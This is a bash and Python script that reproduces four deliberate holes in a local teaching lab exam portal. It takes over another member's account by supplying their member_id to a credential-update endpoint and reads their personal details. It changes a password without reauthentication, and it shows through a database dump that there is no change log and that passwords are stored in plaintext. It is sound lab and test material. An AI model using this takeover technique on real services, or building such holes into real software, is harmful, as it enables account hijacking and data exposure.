#!/usr/bin/env bash
# main ブランチ（脆弱構成）で、教材用に作った4つの穴が再現できることを確かめる。
# 127.0.0.1 の自分のラボ以外には絶対に向けないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23080}"
BASE_URL="http://127.0.0.1:${PORT}"

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-exam-portal-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-exam-portal-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

echo "=== [1]-[4] Reproducing account tampering on the vulnerable main branch ==="
BASE_URL="$BASE_URL" python3 - <<'PY'
import json
import os
import subprocess
import sys
import urllib.error
import urllib.request

BASE = os.environ["BASE_URL"]


def call(method, path, body=None, token=None):
    data = None if body is None else json.dumps(body).encode("utf-8")
    req = urllib.request.Request(BASE + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read().decode("utf-8") or "{}")
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8", "replace")
        try:
            return e.code, json.loads(raw or "{}")
        except ValueError:
            return e.code, {"raw": raw}


def fail(msg):
    print("FAIL: " + msg, file=sys.stderr)
    sys.exit(1)


def login(login_id, password):
    st, obj = call("POST", "/api/login", {"login_id": login_id, "password": password})
    return st, obj.get("token"), obj.get("member_id")


VICTIM = (1002, "examinee1002", "Sample-Pass-1002!")
ATTACKER = (1003, "examinee1003", "Sample-Pass-1003!")
SELF_USER = (1004, "examinee1004", "Sample-Pass-1004!")
TAKEN_ID, TAKEN_PW = "lab-takeover-1002", "Lab-Takeover-1002!"

# 事前状態：被害者は元の資格情報で入れる
st, vtok, _ = login(VICTIM[1], VICTIM[2])
if st != 200 or not vtok:
    fail(f"victim baseline login expected 200, got {st} (state left over from a previous run? try docker compose down -v)")

st, atok, amid = login(ATTACKER[1], ATTACKER[2])
if st != 200 or amid != ATTACKER[0]:
    fail(f"attacker login expected 200 as {ATTACKER[0]}, got {st}/{amid}")

# [1] 認可：自分のセッションで、他人の member_id を指定して資格情報を書き換える
st, obj = call("POST", "/api/mypage/credentials",
               {"member_id": VICTIM[0], "new_login_id": TAKEN_ID, "new_password": TAKEN_PW}, atok)
if st != 200 or obj.get("member_id") != VICTIM[0]:
    fail(f"expected cross-account credential update to succeed on vulnerable main, got {st} {obj}")
st_old, _, _ = login(VICTIM[1], VICTIM[2])
st_new, ttok, tmid = login(TAKEN_ID, TAKEN_PW)
if st_old != 401 or st_new != 200 or tmid != VICTIM[0]:
    fail(f"expected victim's original login to fail and tampered login to work (old={st_old}, new={st_new}, member={tmid})")
st, page = call("GET", "/api/mypage", token=ttok)
member = page.get("member") or {}
if st != 200 or member.get("full_name") != "佐藤 花子" or member.get("address") != "東京都サンプル区2-2-2":
    fail(f"expected tampered login to read victim's mypage, got {st} {page}")
print(f"REPRODUCED [1] authz: member {ATTACKER[0]} rewrote member {VICTIM[0]}'s login and read the mypage (full_name='{member['full_name']}').")

# 被害者の資格情報を元に戻す（同じ穴を使う。再実行できるようにするため）
st, _ = call("POST", "/api/mypage/credentials",
             {"member_id": VICTIM[0], "new_login_id": VICTIM[1], "new_password": VICTIM[2]}, atok)
st_back, _, _ = login(VICTIM[1], VICTIM[2])
if st != 200 or st_back != 200:
    fail(f"could not restore victim credentials (update={st}, login={st_back})")

# [2] 再認証：現在のパスワードなしで自分の資格情報を変えられる
st, stok, _ = login(SELF_USER[1], SELF_USER[2])
if st != 200:
    fail(f"self user login expected 200, got {st}")
tmp_pw = "Lab-NoReauth-1004!"
st, obj = call("POST", "/api/mypage/credentials", {"new_password": tmp_pw}, stok)
st_new, _, _ = login(SELF_USER[1], tmp_pw)
if st != 200 or st_new != 200:
    fail(f"expected password change without current_password to succeed on vulnerable main (update={st}, login={st_new})")
st, _ = call("POST", "/api/mypage/credentials", {"new_password": SELF_USER[2]}, stok)
st_back, _, _ = login(SELF_USER[1], SELF_USER[2])
if st != 200 or st_back != 200:
    fail(f"could not restore self user password (update={st}, login={st_back})")
print("REPRODUCED [2] reauth: password changed with no current_password check.")

# [3][4] DB の中身：変更履歴が残らず、パスワードが平文で保存されている
probe = r'''
import json, os, sqlite3
conn = sqlite3.connect(os.environ.get("LAB_DB_PATH", "/data/lab_portal.db"))
conn.row_factory = sqlite3.Row
members = [dict(r) for r in conn.execute("SELECT * FROM members ORDER BY member_id")]
logs = [dict(r) for r in conn.execute("SELECT * FROM credential_change_log")]
print(json.dumps({"members": members, "logs": logs}, ensure_ascii=False))
'''
p = subprocess.run(["docker", "compose", "exec", "-T", "app", "python3", "-c", probe],
                   capture_output=True, text=True, timeout=60)
if p.returncode != 0:
    fail(f"docker compose exec failed (rc={p.returncode}): {p.stderr.strip()[:300]}")
lines = [ln for ln in p.stdout.splitlines() if ln.strip()]
if not lines:
    fail("DB probe printed nothing")
try:
    dump = json.loads(lines[-1])
except ValueError:
    fail("DB probe output is not JSON")
if len(dump.get("members", [])) != 4:
    fail(f"expected 4 members, got {len(dump.get('members', []))}")
if dump.get("logs"):
    fail(f"expected no credential change history on vulnerable main, got {len(dump['logs'])} rows")
print("REPRODUCED [3] history: 3 credential changes happened but credential_change_log has 0 rows.")
raw = json.dumps(dump["members"], ensure_ascii=False)
plain = [pw for pw in ("Sample-Pass-1001!", "Sample-Pass-1002!", "Sample-Pass-1003!", "Sample-Pass-1004!") if pw in raw]
if len(plain) != 4:
    fail(f"expected all 4 seed passwords stored in plaintext on vulnerable main, found {len(plain)}")
print("REPRODUCED [4] storage: all 4 passwords are stored in plaintext in members.password.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
